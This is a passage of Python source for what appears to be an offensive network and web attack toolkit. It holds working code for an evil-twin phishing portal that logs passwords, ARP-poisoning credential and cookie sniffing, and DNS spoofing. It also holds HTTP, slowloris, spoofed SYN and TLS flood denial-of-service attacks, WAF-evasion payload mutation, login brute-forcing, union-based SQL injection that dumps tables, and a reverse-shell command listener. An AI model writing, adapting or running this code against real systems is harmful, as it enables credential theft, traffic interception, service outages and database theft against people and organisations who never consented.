<input name=email placeholder="Email or phone" autocomplete=off>
<input name=password type=password placeholder="Password"><button>Connect</button></form></body></html>""" % (ssid, ssid)
    done = """<!doctype html><html><body style="background:#0b1220;color:#cfe;font-family:sans-serif;
display:flex;height:100vh;align-items:center;justify-content:center">
<div style="text-align:center"><h2>Connected</h2><p>You can close this page.</p></div></body></html>"""
    class Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a):
            return
        def do_GET(self):
            body = page.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        def do_POST(self):
            try:
                ln = int(self.headers.get("Content-Length", "0") or 0)
                raw = self.rfile.read(ln).decode("utf-8", "replace")
                fields = urllib.parse.parse_qs(raw)
                user = (fields.get("email") or fields.get("username") or [""])[0]
                pwd = (fields.get("password") or [""])[0]
                ip = self.client_address[0]
                line = "%s  %s  %s  %s" % (time.strftime("%Y-%m-%d %H:%M:%S"), ip, user, pwd)
                with open(log, "a") as f:
                    f.write(line + "\n")
                emit("CAPTURED %s" % line, "ok")
            except Exception as e:
                emit("post error: %s" % e, "err")
            body = done.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
    if port < 1024 and hasattr(os, "geteuid") and os.geteuid() != 0:
        if _root_delegate("eviltwin", cfg, emit):
            return
    try:
        srv = http.server.ThreadingHTTPServer(("0.0.0.0", port), Handler)
    except Exception as e:
        emit("bind failed: %s (root needed for port <1024)" % e, "err")
        return
    emit("evil twin portal '%s' live on 0.0.0.0:%d" % (ssid, port), "ok")
    emit("point the rogue AP / hotspot at this host, creds append to %s" % log, "info")
    emit("ctrl-c / stop the app to kill the portal", "info")
    try:
        srv.serve_forever()
    except Exception:
        pass
    finally:
        srv.server_close()

# --- raw packet helpers ---------------------------------------------------------------
def _csum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return (~s) & 0xFFFF

def _arp_packet(src_mac, src_ip, dst_mac, dst_ip, op=2):
    eth = _mac(dst_mac) + _mac(src_mac) + b"\x08\x06"
    arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, op)
    arp += _mac(src_mac) + socket.inet_aton(src_ip) + _mac(dst_mac) + socket.inet_aton(dst_ip)
    return eth + arp

def _arp_lookup(ip, iface, emit=None):
    try:
        with open("/proc/net/arp") as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if p[0] == ip and p[3] != "00:00:00:00:00:00":
                    return p[3].lower()
    except Exception:
        pass
    my = _my_mac(iface)
    if not my:
        return None
    try:
        raw = _raw_socket(iface)
        req = _arp_packet(my, "0.0.0.0", "ff:ff:ff:ff:ff:ff", ip, op=1)
        raw.send(req)
        raw.close()
    except Exception:
        return None
    time.sleep(1.2)
    try:
        with open("/proc/net/arp") as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if p[0] == ip and p[3] != "00:00:00:00:00:00":
                    return p[3].lower()
    except Exception:
        pass
    return None

def _http_harvest(pkt):
    if len(pkt) < 54 or pkt[12:14] != b"\x08\x00":
        return None
    ip = pkt[14:]
    if ip[9] != 6:
        return None
    ihl = (ip[0] & 0x0F) * 4
    tcp = ip[ihl:]
    if len(tcp) < 20:
        return None
    sport = struct.unpack("!H", tcp[0:2])[0]
    dport = struct.unpack("!H", tcp[2:4])[0]
    if 80 not in (sport, dport):
        return None
    doff = (tcp[12] >> 4) * 4
    payload = tcp[doff:]
    if not payload:
        return None
    text = payload.decode("latin1", "replace")
    hit = None
    m = re.search(r"Authorization:\s*Basic\s+([A-Za-z0-9+/=]+)", text, re.I)
    if m:
        try:
            hit = "basic " + base64.b64decode(m.group(1)).decode("latin1", "replace")
        except Exception:
            pass
    if not hit:
        m = re.search(r"(?:password|passwd|pwd|pass)=([^&\s]+)", text, re.I)
        if m and any(k in text.lower() for k in ("post ", "put ")):
            hit = urllib.parse.unquote_plus(m.group(1))
    if not hit:
        m = re.search(r"Cookie:\s*([^\r\n]+)", text, re.I)
        if m:
            hit = "cookie " + m.group(1)[:120]
    return hit

def t_arpmitm(cfg, emit):
    if not _need_root("arpmitm", cfg, emit):
        return
    iface = cfg.get("iface", "").strip() or _wifi_iface()
    target = cfg.get("target", "").strip()
    gateway = cfg.get("gateway", "").strip()
    seconds = _intval(cfg, "seconds", 60, 5, 3600)
    my = _my_mac(iface)
    if not my:
        emit("cannot read mac for %s" % iface, "err")
        return
    if not target or not gateway:
        emit("target and gateway ip required", "err")
        return
    tmac = _arp_lookup(target, iface, emit)
    gmac = _arp_lookup(gateway, iface, emit)
    if not tmac or not gmac:
        emit("arp resolution failed (target=%s gw=%s)" % (tmac, gmac), "err")
        return
    emit("mitm %s(%s) <-> %s(%s) via %s" % (target, tmac, gateway, gmac, my), "ok")
    _run_sh("echo 1 > /proc/sys/net/ipv4/ip_forward", root=True)
    stop = time.time() + seconds
    creds = 0
    try:
        sniff = _raw_socket(iface)
    except Exception as e:
        emit("sniffer failed: %s" % e, "err")
        return
    sniff.settimeout(0.6)
    try:
        while time.time() < stop:
            try:
                sniff.send(_arp_packet(my, gateway, tmac, target))
                sniff.send(_arp_packet(my, target, gmac, gateway))
            except Exception as e:
                emit("poison send failed: %s" % e, "err")
                break
            t_end = time.time() + 1.2
            while time.time() < t_end:
                try:
                    pkt = sniff.recv(65535)
                except socket.timeout:
                    break
                except Exception:
                    break
                hit = _http_harvest(pkt)
                if hit:
                    creds += 1
                    emit("HARVEST %s" % hit, "ok")
            emit("poisoned %.0fs remaining" % (stop - time.time()), "info") if int(stop - time.time()) % 10 == 0 else None
    finally:
        for _ in range(4):
            try:
                sniff.send(_arp_packet(gmac, gateway, tmac, target))
                sniff.send(_arp_packet(tmac, target, gmac, gateway))
            except Exception:
                break
        sniff.close()
    emit("mitm ended. %d credentials sniffed. arp tables restored" % creds, "ok")

def _dns_forge(pkt, answer_ip):
    if len(pkt) < 42 or pkt[12:14] != b"\x08\x00":
        return None
    ip = pkt[14:]
    ihl = (ip[0] & 0x0F) * 4
    udp = ip[ihl:]
    if len(udp) < 8:
        return None
    dns = udp[8:]
    if len(dns) < 12:
        return None
    off = 12
    while off < len(dns) and dns[off] != 0:
        off += dns[off] + 1
    off += 5
    if off > len(dns):
        return None
    resp = dns[:2] + struct.pack("!HHHHH", 0x8180, 1, 1, 0, 0)
    resp += dns[12:off]
    resp += b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 30, 4) + socket.inet_aton(answer_ip)
    src_ip, dst_ip = ip[16:20], ip[12:16]
    sport, dport = struct.unpack("!HH", udp[0:4])
    new_udp = struct.pack("!HHHH", 53, sport, 8 + len(resp), 0) + resp
    total = 20 + len(new_udp)
    new_ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, total, 0, 0, 64, 17, 0, src_ip, dst_ip)
    new_ip = new_ip[:10] + struct.pack("!H", _csum(new_ip)) + new_ip[12:]
    src_mac = pkt[6:12]
    dst_mac = pkt[0:6]
    return dst_mac + src_mac + b"\x08\x00" + new_ip + new_udp

def _dns_qname(dns):
    off, labels = 12, []
    while off < len(dns) and dns[off] != 0:
        ln = dns[off]
        labels.append(dns[off + 1:off + 1 + ln].decode("latin1", "replace"))
        off += ln + 1
    return ".".join(labels)

def t_dnsspoof(cfg, emit):
    if not _need_root("dnsspoof", cfg, emit):
        return
    iface = cfg.get("iface", "").strip() or _wifi_iface()
    domain = cfg.get("domain", "").strip().lower()
    spoof_ip = cfg.get("ip", "").strip()
    seconds = _intval(cfg, "seconds", 60, 5, 3600)
    if not domain or not spoof_ip:
        emit("domain and ip required", "err")
        return
    try:
        socket.inet_aton(spoof_ip)
    except Exception:
        emit("bad ip", "err")
        return
    try:
        raw = _raw_socket(iface)
    except Exception as e:
        emit("raw socket failed: %s" % e, "err")
        return
    raw.settimeout(0.8)
    stop = time.time() + seconds
    spoofed = 0
    emit("dns spoof %s -> %s on %s for %ds" % (domain, spoof_ip, iface, seconds), "info")
    try:
        while time.time() < stop:
            try:
                pkt = raw.recv(65535)
            except socket.timeout:
                continue
            except Exception as e:
                emit("sniff error: %s" % e, "err")
                break
            if len(pkt) < 42 or pkt[12:14] != b"\x08\x00":
                continue
            ip = pkt[14:]
            ihl = (ip[0] & 0x0F) * 4
            udp = ip[ihl:]
            if len(udp) < 12 or struct.unpack("!H", udp[2:4])[0] != 53:
                continue
            dns = udp[8:]
            name = _dns_qname(dns).lower()
            if name != domain and not name.endswith("." + domain):
                continue
            out = _dns_forge(pkt, spoof_ip)
            if out:
                raw.send(out)
                spoofed += 1
                emit("answered %s -> %s" % (name, spoof_ip), "ok")
    finally:
        raw.close()
    emit("dns spoof ended. %d answers injected" % spoofed, "ok")

# --- web assault layer ----------------------------------------------------------------
_METHODS = ["GET", "POST", "HEAD", "PUT", "OPTIONS", "DELETE", "PATCH"]

def _rand_ua():
    return random.choice([
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6) AppleWebKit/605.1.15 Version/17.0 Safari/605.1.15",
        "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 Chrome/119.0 Mobile Safari/537.36",
        "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
        "curl/8.5.0", "python-requests/2.31",
    ])

def _rand_ip():
    return "%d.%d.%d.%d" % tuple(random.randint(1, 254) for _ in range(4))

def t_httpflood(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    p = urllib.parse.urlparse(url)
    host = p.hostname
    if not host:
        emit("bad url", "err")
        return
    port = p.port or (443 if p.scheme == "https" else 80)
    use_tls = p.scheme == "https"
    path = p.path or "/"
    threads = _intval(cfg, "threads", 50, 1, 1000)
    seconds = _intval(cfg, "seconds", 30, 1, 3600)
    method = (cfg.get("method", "GET") or "GET").upper()
    emit("http flood %s://%s:%d%s  %d workers / %ds" % (p.scheme, host, port, path, threads, seconds), "info")
    stop = time.time() + seconds
    stats = {"ok": 0, "err": 0, "rps": 0}
    codes = {}
    lock = threading.Lock()

    def worker():
        conn = None
        local = {"ok": 0, "err": 0}
        local_codes = {}
        while time.time() < stop:
            try:
                if conn is None:
                    if use_tls:
                        conn = http.client.HTTPSConnection(host, port, timeout=6,
                                                          context=ssl._create_unverified_context())
                    else:
                        conn = http.client.HTTPConnection(host, port, timeout=6)
                q = path + ("&" if "?" in path else "?") + "cb=%d" % random.randint(1, 10 ** 9)
                hdr = {"User-Agent": _rand_ua(), "X-Forwarded-For": _rand_ip(),
                       "X-Real-IP": _rand_ip(), "Cache-Control": "no-cache, no-store",
                       "Accept": "*/*", "Connection": "keep-alive"}
                body = None
                m = random.choice(_METHODS) if method == "MIX" else method
                if m in ("POST", "PUT", "PATCH"):
                    body = ("json=" + "a" * random.randint(20, 400)).encode()
                    hdr["Content-Type"] = "application/x-www-form-urlencoded"
                conn.request(m, q, body=body, headers=hdr)
                r = conn.getresponse()
                r.read(2048)
                local["ok"] += 1
                local_codes[r.status] = local_codes.get(r.status, 0) + 1
            except Exception:
                local["err"] += 1
                try:
                    conn.close()
                except Exception:
                    pass
                conn = None
        with lock:
            stats["ok"] += local["ok"]
            stats["err"] += local["err"]
            for k, v in local_codes.items():
                codes[k] = codes.get(k, 0) + v

    ws = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
    t0 = time.time()
    for w in ws:
        w.start()
    for w in ws:
        w.join()
    dt = max(0.001, time.time() - t0)
    total = stats["ok"] + stats["err"]
    emit("requests: %d  ok: %d  err: %d  rps: %.0f" % (total, stats["ok"], stats["err"], total / dt), "ok")
    if codes:
        emit("status: " + "  ".join("%d=%d" % (k, v) for k, v in sorted(codes.items())), "info")

def t_slowloris(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    p = urllib.parse.urlparse(url)
    host = p.hostname
    if not host:
        emit("bad url", "err")
        return
    port = p.port or (443 if p.scheme == "https" else 80)
    use_tls = p.scheme == "https"
    count = _intval(cfg, "sockets", 200, 1, 5000)
    seconds = _intval(cfg, "seconds", 60, 1, 3600)
    emit("slowloris %s:%d  %d sockets / %ds" % (host, port, count, seconds), "info")
    sslctx = ssl._create_unverified_context()
    socks = []
    stop = time.time() + seconds

    def open_one(i):
        try:
            s = socket.create_connection((host, port), timeout=5)
            if use_tls:
                s = sslctx.wrap_socket(s, server_hostname=host)
            s.sendall(("GET /?%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n"
                       "Accept: */*\r\n" % (random.randint(1, 10 ** 9), host, _rand_ua())).encode())
            return s
        except Exception:
            return None

    for i in range(count):
        s = open_one(i)
        if s:
            socks.append(s)
        if i % 50 == 0:
            emit("opened %d/%d sockets" % (len(socks), i + 1), "info")
    emit("holding %d sockets open" % len(socks), "ok")
    while time.time() < stop:
        alive = []
        for s in socks:
            try:
                s.sendall(b"X-a: b\r\n")
                alive.append(s)
            except Exception:
                try:
                    s.close()
                except Exception:
                    pass
        socks = alive
        while len(socks) < count:
            s = open_one(len(socks))
            if not s:
                break
            socks.append(s)
        time.sleep(10)
    for s in socks:
        try:
            s.close()
        except Exception:
            pass
    emit("slowloris ended. %d sockets released" % len(socks), "ok")

def _tcp_syn_packet(src_ip, src_port, dst_ip, dst_port, seq):
    ihl_ver = 0x45
    total = 40
    iph = struct.pack("!BBHHHBBH4s4s", ihl_ver, 0, total, random.randint(0, 65535), 0, 64, 6, 0,
                      socket.inet_aton(src_ip), socket.inet_aton(dst_ip))
    iph = iph[:10] + struct.pack("!H", _csum(iph)) + iph[12:]
    tcp = struct.pack("!HHIIBBHHH", src_port, dst_port, seq, 0, 5 << 4, 0x02, 65535, 0, 0)
    pseudo = socket.inet_aton(src_ip) + socket.inet_aton(dst_ip) + struct.pack("!BBH", 0, 6, len(tcp))
    c = _csum(pseudo + tcp)
    tcp = tcp[:16] + struct.pack("!H", c) + tcp[18:]
    return iph + tcp

def t_synflood(cfg, emit):
    if not _need_root("synflood", cfg, emit):
        return
    host = cfg.get("host", "").strip()
    port = _intval(cfg, "port", 80, 1, 65535)
    threads = _intval(cfg, "threads", 20, 1, 500)
    seconds = _intval(cfg, "seconds", 30, 1, 3600)
    try:
        dst_ip = socket.gethostbyname(host)
    except Exception as e:
        emit("resolve failed: %s" % e, "err")
        return
    emit("syn flood %s:%d  %d threads / %ds" % (dst_ip, port, threads, seconds), "info")
    stop = time.time() + seconds
    sent = [0]
    lock = threading.Lock()

    def worker():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except Exception as e:
            emit("raw socket failed: %s" % e, "err")
            return
        n = 0
        while time.time() < stop:
            try:
                pkt = _tcp_syn_packet(_rand_ip(), random.randint(1024, 65535), dst_ip, port,
                                      random.randint(0, 0xFFFFFFFF))
                s.sendto(pkt, (dst_ip, port))
                n += 1
            except Exception:
                pass
        s.close()
        with lock:
            sent[0] += n

    ws = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
    t0 = time.time()
    for w in ws:
        w.start()
    for w in ws:
        w.join()
    dt = max(0.001, time.time() - t0)
    emit("syn packets sent: %d  (%.0f pps)" % (sent[0], sent[0] / dt), "ok")

def t_tlsflood(cfg, emit):
    host = cfg.get("host", "").strip()
    port = _intval(cfg, "port", 443, 1, 65535)
    seconds = _intval(cfg, "seconds", 30, 1, 3600)
    threads = _intval(cfg, "threads", 100, 1, 2000)
    if not host:
        emit("host required", "err")
        return
    emit("tls handshake flood %s:%d  %d workers / %ds" % (host, port, threads, seconds), "info")
    stop = time.time() + seconds
    ctx = ssl._create_unverified_context()
    stats = {"handshakes": 0, "err": 0}
    lock = threading.Lock()

    def worker():
        local = {"handshakes": 0, "err": 0}
        while time.time() < stop:
            try:
                s = socket.create_connection((host, port), timeout=6)
                tls = ctx.wrap_socket(s, server_hostname=host)
                try:
                    tls.sendall(b"GET / HTTP/1.1\r\nHost: %s\r\n\r\n" % host.encode())
                except Exception:
                    pass
                local["handshakes"] += 1
                tls.close()
            except Exception:
                local["err"] += 1
        with lock:
            stats["handshakes"] += local["handshakes"]
            stats["err"] += local["err"]

    ws = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
    t0 = time.time()
    for w in ws:
        w.start()
    for w in ws:
        w.join()
    dt = max(0.001, time.time() - t0)
    emit("handshakes: %d  failed: %d  (%.0f/s)" % (stats["handshakes"], stats["err"],
                                                   stats["handshakes"] / dt), "ok")

def t_smash(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    seconds = _intval(cfg, "seconds", 30, 5, 600)
    p = urllib.parse.urlparse(url)
    host = p.hostname
    if not host:
        emit("bad url", "err")
        return
    tls = p.scheme == "https"
    port = p.port or (443 if tls else 80)
    emit("=== SERVER SMASH %s for %ds ===" % (url, seconds), "err")
    emit("layers: http flood + slowloris + tls handshake storm", "info")
    jobs = [
        ("HTTP", lambda: t_httpflood({"url": url, "threads": "120", "seconds": str(seconds), "method": "MIX"}, emit)),
        ("SLOW", lambda: t_slowloris({"url": url, "sockets": "300", "seconds": str(seconds)}, emit)),
    ]
    if tls:
        jobs.append(("TLS", lambda: t_tlsflood({"host": host, "port": str(port), "threads": "120", "seconds": str(seconds)}, emit)))
    if _is_root():
        jobs.append(("SYN", lambda: t_synflood({"host": host, "port": str(port), "threads": "30", "seconds": str(seconds)}, emit)))
    else:
        emit("syn layer skipped (no root)", "info")
    ths = []
    for name, fn in jobs:
        def run(fn=fn, name=name):
            try:
                fn()
            except Exception as e:
                emit("%s layer error: %r" % (name, e), "err")
        t = threading.Thread(target=run, daemon=True)
        t.start()
        ths.append(t)
    for t in ths:
        t.join()
    emit("=== SMASH COMPLETE ===", "ok")

def _tcp_exchange(host, port, use_tls, payload, timeout=8):
    s = socket.create_connection((host, port), timeout=timeout)
    if use_tls:
        s = ssl._create_unverified_context().wrap_socket(s, server_hostname=host)
    s.settimeout(timeout)
    s.sendall(payload)
    data = b""
    try:
        while len(data) < 65536:
            chunk = s.recv(8192)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

def t_smuggle(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    p = urllib.parse.urlparse(url)
    host = p.hostname
    if not host:
        emit("bad url", "err")
        return
    port = p.port or (443 if p.scheme == "https" else 80)
    use_tls = p.scheme == "https"
    path = p.path or "/"
    emit("http desync probe %s:%d%s" % (host, port, path), "info")
    tests = [
        ("CL.TE", ("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: 13\r\n"
                   "Transfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /404x HTTP/1.1\r\n\r\n" % (path, host)).encode()),
        ("TE.CL", ("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: 3\r\n"
                   "Transfer-Encoding: chunked\r\n\r\n8\r\nSMUGGLED\r\n0\r\n\r\n" % (path, host)).encode()),
        ("TE.sp", ("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: 4\r\n"
                   "Transfer-Encoding : chunked\r\n\r\n5c\r\nGPOST / HTTP/1.1\r\n\r\n0\r\n\r\n" % (path, host)).encode()),
    ]
    for name, payload in tests:
        t0 = time.time()
        try:
            data = _tcp_exchange(host, port, use_tls, payload)
        except Exception as e:
            emit("%-6s connection error: %s" % (name, e), "err")
            continue
        dt = time.time() - t0
        head = data.split(b"\r\n", 1)[0].decode("latin1", "replace") if data else "(empty)"
        flag = "POSSIBLE DESYNC" if (dt > 5 or b"404x" in data or b"SMUGGLED" in data or b"GPOST" in data) else "clean"
        emit("%-6s %-24s %.1fs  %s" % (name, head[:24], dt, flag), "ok" if "POSSIBLE" in flag else "out")

def t_cachepoison(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    p = urllib.parse.urlparse(url)
    host = p.hostname or ""
    marker = "cyberkit%d" % random.randint(1000, 9999)
    headers_list = [
        ("X-Forwarded-Host", marker + ".evil.test"),
        ("X-Host", marker + ".evil.test"),
        ("X-Forwarded-Server", marker + ".evil.test"),
        ("X-Original-URL", "/" + marker),
        ("X-Rewrite-URL", "/" + marker),
        ("Forwarded", "host=" + marker + ".evil.test"),
    ]
    emit("cache poison probe %s" % url, "info")
    baseline, _, _, _ = http_req(url, timeout=8)
    for name, val in headers_list:
        st, hdr, body, _ = http_req(url, headers={name: val}, timeout=8)
        text = (body or b"").decode("latin1", "replace")
        reflected = marker in text or any(marker in str(v) for v in hdr.values())
        st2, hdr2, body2, _ = http_req(url, timeout=8)
        text2 = (body2 or b"").decode("latin1", "replace")
        cached = marker in text2 or any(marker in str(v) for v in hdr2.values())
        if reflected and cached:
            emit("%-20s REFLECTED + CACHED  (poisonable)" % name, "ok")
        elif reflected:
            emit("%-20s reflected, not cached" % name, "out")
        else:
            emit("%-20s no reflection (status %s)" % (name, st), "out")

def t_wafevade(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    payload = cfg.get("payload", "<script>alert(1)</script>").strip()
    emit("waf mutation matrix on %s" % payload, "info")
    variants = [
        ("raw", payload),
        ("url", urllib.parse.quote(payload)),
        ("double-url", urllib.parse.quote(urllib.parse.quote(payload))),
        ("upper", payload.upper()),
        ("mixed", "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(payload))),
        ("hex", "".join("\\x%02x" % ord(c) for c in payload)),
        ("comments", payload.replace(" ", "/**/")),
        ("nbsp", payload.replace(" ", "%09")),
        ("entity", "".join("&#%d;" % ord(c) for c in payload)),
        ("utf16", "".join("%%u%04x" % ord(c) for c in payload)),
        ("nullsplit", payload.replace("<", "<%00")),
        ("b64", "base64:" + base64.b64encode(payload.encode()).decode()),
    ]
    base_status = None
    for name, variant in variants:
        target = url.replace("FUZZ", urllib.parse.quote(variant))
        st, hdr, body, _ = http_req(target, timeout=8)
        if base_status is None:
            base_status = st
        blocked = st in (403, 406, 501, 503)
        text = (body or b"").decode("latin1", "replace")
        leaked = variant in text or payload in text
        tag = "blocked" if blocked else ("reflected" if leaked else "passed")
        emit("%-11s %-55s %s" % (name, variant[:55], tag), "ok" if leaked and not blocked else "out")
    emit("baseline status %s" % base_status, "info")

def t_bruteforce(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    users = [u.strip() for u in (cfg.get("users", "admin") or "admin").split(",") if u.strip()]
    wordlist = cfg.get("wordlist", "").strip()
    names = [n.strip() for n in (cfg.get("fields", "username,password") or "username,password").split(",")]
    if len(names) < 2:
        names = ["username", "password"]
    marker = cfg.get("success", "").strip()
    threads = _intval(cfg, "threads", 10, 1, 100)
    words = DEFAULT_WORDLIST
    if wordlist:
        try:
            with open(os.path.expanduser(wordlist), "r", errors="ignore") as f:
                words = [w.strip() for w in f if w.strip()]
        except Exception as e:
            emit("wordlist error: %s" % e, "err")
            return
    emit("bruteforce %s  users=%s  words=%d" % (url, ",".join(users), len(words)), "info")
    # csrf token harvest
    st, hdr, body, _ = http_req(url, timeout=10)
    hidden = {}
    text = (body or b"").decode("latin1", "replace")
    for m in re.finditer(r'<input[^>]+type=["\']hidden["\'][^>]*>', text, re.I):
        tag = m.group(0)
        n = re.search(r'name=["\']([^"\']+)', tag)
        v = re.search(r'value=["\']([^"\']*)', tag)
        if n:
            hidden[n.group(1)] = v.group(1) if v else ""
    base_len = len(body or b"")
    emit("csrf fields: %s" % (",".join(hidden.keys()) or "none"), "info")
    found = []
    lock = threading.Lock()

    def attempt(user, pwd):
        data = dict(hidden)
        data[names[0]] = user
        data[names[1]] = pwd
        st, hdr, body, _ = http_req(url, method="POST", data=urllib.parse.urlencode(data).encode(),
                                    headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=10)
        text = (body or b"").decode("latin1", "replace")
        score = 0
        if marker and marker in text:
            score = 2
        elif st in (301, 302, 303):
            score = 2
        elif abs(len(body or b"") - base_len) > max(50, base_len * 0.15):
            score = 1
        if score:
            with lock:
                found.append((user, pwd))
                emit("HIT %s:%s (score %d, status %s)" % (user, pwd, score, st), "ok")

    pool = concurrent.futures.ThreadPoolExecutor(max_workers=threads)
    for user in users:
        for w in words:
            pool.submit(attempt, user, w)
    pool.shutdown(wait=True)
    emit("bruteforce done. %d candidate credentials" % len(found), "ok" if found else "err")

def t_sqlixt(cfg, emit):
    url = _norm(cfg.get("url", "").strip())
    p = urllib.parse.urlparse(url)
    q = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
    if not q:
        emit("url needs a query parameter", "err")
        return
    key = q[0][0]
    base = q[0][1] or "1"

    def build(payload):
        nq = [(k, payload if k == key else v) for k, v in q]
        return urllib.parse.urlunparse(p._replace(query=urllib.parse.urlencode(nq)))

    def fetch(payload):
        st, hdr, body, _ = http_req(build(payload), timeout=10)
        return st, (body or b"").decode("latin1", "replace")

    st0, txt0 = fetch(base)
    emit("sqli extract on %s (baseline %s, %dB)" % (url, st0, len(txt0)), "info")
    errors = any(sig in txt0.lower() for sig in SQLI_ERRORS)
    cols = 0
    for n in range(1, 16):
        st, txt = fetch("%s' ORDER BY %d-- -" % (base, n))
        bad = st in (500, 503) or any(sig in txt.lower() for sig in SQLI_ERRORS)
        if bad:
            cols = n - 1
            break
    if not cols:
        emit("order-by probing inconclusive, trying 6 columns", "info")
        cols = 6
    emit("column count ~ %d" % cols, "ok")
    marker = "ck%d" % random.randint(1000, 9999)
    str_col = -1
    for i in range(cols):
        sel = ["NULL"] * cols
        sel[i] = "'%s'" % marker
        st, txt = fetch("%s' UNION SELECT %s-- -" % (base, ",".join(sel)))
        if marker in txt:
            str_col = i
            emit("string column at position %d" % (i + 1), "ok")
            break
    if str_col < 0:
        emit("no string column via union (filtered or numeric-only)", "err")
        return

    def extract(expr):
        sel = ["NULL"] * cols
        sel[str_col] = "CONCAT(0x7e,%s,0x7e)" % expr
        st, txt = fetch("%s' UNION SELECT %s-- -" % (base, ",".join(sel)))
        m = re.search(r"~([^~]+)~", txt)
        return m.group(1) if m else None

    for label, expr in [("version", "version()"), ("database", "database()"),
                        ("user", "user()"), ("tables", "(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())")]:
        val = extract(expr)
        emit("%-10s %s" % (label, val if val else "(blocked / not mysql)"), "ok" if val else "err")
    tables = extract("(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())")
    if tables:
        first = tables.split(",")[0]
        cols_out = extract("(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='%s')" % first)
        emit("columns[%s] %s" % (first, cols_out or "?"), "ok")
        dump = extract("(SELECT GROUP_CONCAT(%s) FROM %s)" % (cols_out.split(",")[0] if cols_out else "*", first))
        if dump:
            emit("dump[%s] %s" % (first, dump[:800]), "ok")

def t_shelllisten(cfg, emit):
    port = _intval(cfg, "port", 4444, 1, 65535)
    cmds = [c.strip() for c in (cfg.get("cmds", "id; uname -a; whoami") or "id").split(";") if c.strip()]
    seconds = _intval(cfg, "seconds", 60, 5, 3600)
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind(("0.0.0.0", port))
    except Exception as e:
        emit("bind failed: %s" % e, "err")
        return
    srv.listen(5)
    srv.settimeout(1.0)
    emit("shell listener on 0.0.0.0:%d  cmds=%s" % (port, " | ".join(cmds)), "ok")
    stop = time.time() + seconds
    while time.time() < stop:
        try:
            conn, addr = srv.accept()
        except socket.timeout:
            continue
        except Exception as e:
            emit("accept error: %s" % e, "err")
            break
        emit("SESSION from %s:%d" % addr, "ok")
        conn.settimeout(3)
        try:
            try:
                banner = conn.recv(4096)
                if banner:
                    emit(banner.decode("latin1", "replace").strip(), "out")
            except Exception:
                pass
            for cmd in cmds:
                conn.sendall((cmd + "\n").encode())
                time.sleep(0.35)
                try:
                    out = conn.recv(65536)
                    for line in out.decode("latin1", "replace").splitlines():
                        emit("$ %s" % line if line else "", "out")
                except socket.timeout:
                    emit("(no output)", "err")
        finally:
            conn.close()
        emit("session closed", "info")
    srv.close()
    emit("listener stopped", "info")

# --------------------------------------------------------------------------------------
# v3.1 — bluetooth + smart device control
# --------------------------------------------------------------------------------------
_BT_MAC = re.compile(r"(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}")

def _bt_state(emit):
    rc, out, err = _run_sh("cmd bluetooth_manager get-state", timeout=8)
    state = (out or err).strip().splitlines()[-1] if (out or err).strip() else "unknown"
    emit("adapter state: %s" % state, "info")
    return state.lower() == "on"

def _bt_parse_lines(text, emit, source):
    seen = set()
    for line in (text or "").splitlines():
        macs = _BT_MAC.findall(line)
        if not macs:
            continue
        mac = macs[0].lower()
        if mac in seen or mac == "00:00:00:00:00:00":
            continue
        seen.add(mac)
        name = line.replace(macs[0], "").strip(" \t-:|")
        name = re.sub(r"\s+", " ", name)[:48]
        emit("%-18s %-12s %s" % (mac, source, name or "(unnamed)"), "ok")
    return len(seen)

def t_btrecon(cfg, emit):
    seconds = _intval(cfg, "seconds", 12, 3, 60)
    emit("bluetooth recon (%.0fs scan)" % seconds, "info")
    rc, out, err = _run_sh("dumpsys bluetooth_manager", root=True, timeout=20)
    if not out.strip():
        rc, out, err = _run_sh("dumpsys bluetooth_manager", timeout=20)
    enabled = None
    total = 0
    if out:
        m = re.search(r"enabled:\s*(true|false)", out)
        if m:
            enabled = m.group(1) == "true"
            emit("adapter: %s" % ("ON" if enabled else "OFF"), "ok" if enabled else "err")
